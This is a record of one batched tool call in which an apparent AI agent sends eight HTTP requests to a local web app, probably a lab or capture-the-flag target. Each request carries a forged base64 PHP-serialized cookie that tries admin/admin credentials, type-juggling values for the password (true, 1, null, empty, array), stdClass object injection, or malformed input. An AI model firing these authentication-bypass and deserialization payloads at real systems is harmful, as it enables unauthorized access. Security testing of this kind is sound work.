# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"ck_admin_admin","params":{"headers":{"Cookie":"creds=YToyOntzOjg6InVzZXJuYW1lIjtzOjU6ImFkbWluIjtzOjg6InBhc3N3b3JkIjtzOjU6ImFkbWluIjt9"},"max-body-size":700,"method":"GET","timeout":10,"url":"http://127.0.0.1:32921/index.php"},"reason":"cookie 伪造 admin/admin","tool_name":"do_http_request"},{"identifier":"ck_pw_true","params":{"headers":{"Cookie":"creds=YToyOntzOjg6InVzZXJuYW1lIjtzOjU6ImFkbWluIjtzOjg6InBhc3N3b3JkIjtiOjE7fQ=="},"max-body-size":700,"method":"GET","timeout":10,"url":"http://127.0.0.1:32921/index.php"},"reason":"password 布尔 true 类型混淆","tool_name":"do_http_request"},{"identifier":"ck_pw_int1","params":{"headers":{"Cookie":"creds=YToyOntzOjg6InVzZXJuYW1lIjtzOjU6ImFkbWluIjtzOjg6InBhc3N3b3JkIjtpOjE7fQ=="},"max-body-size":700,"method":"GET","timeout":10,"url":"http://127.0.0.1:32921/index.php"},"reason":"password 整数 1","tool_name":"do_http_request"},{"identifier":"ck_pw_null","params":{"headers":{"Cookie":"creds=YToyOntzOjg6InVzZXJuYW1lIjtzOjU6ImFkbWluIjtzOjg6InBhc3N3b3JkIjtOO30="},"max-body-size":700,"method":"GET","timeout":10,"url":"http://127.0.0.1:32921/index.php"},"reason":"password null","tool_name":"do_http_request"},{"identifier":"ck_pw_empty","params":{"headers":{"Cookie":"creds=YToyOntzOjg6InVzZXJuYW1lIjtzOjU6ImFkbWluIjtzOjg6InBhc3N3b3JkIjtzOjA6IiI7fQ=="},"max-body-size":700,"method":"GET","timeout":10,"url":"http://127.0.0.1:32921/index.php"},"reason":"password 空字符串","tool_name":"do_http_request"},{"identifier":"ck_pw_array","params":{"headers":{"Cookie":"creds=YToyOntzOjg6InVzZXJuYW1lIjtzOjU6ImFkbWluIjtzOjg6InBhc3N3b3JkIjthOjE6e2k6MDtzOjE6IngiO319"},"max-body-size":700,"method":"GET","timeout":10,"url":"http://127.0.0.1:32921/index.php"},"reason":"password 数组","tool_name":"do_http_request"},{"identifier":"ck_obj_stdclass","params":{"headers":{"Cookie":"creds=Tzo4OiJzdGRDbGFzcyI6MTp7czo4OiJ1c2VybmFtZSI7czo1OiJhZG1pbiI7fQ=="},"max-body-size":700,"method":"GET","timeout":10,"url":"http://127.0.0.1:32921/index.php"},"reason":"对象注入 stdClass","tool_name":"do_http_request"},{"identifier":"ck_invalid_b64","params":{"headers":{"Cookie":"creds=%%%"},"max-body-size":700,"method":"GET","timeout":10,"url":"http://127.0.0.1:32921/index.php"},"reason":"非法 base64 观察报错/代码路径","tool_name":"do_http_request"}],"identifier":"cookie_tamper_tests"}
```

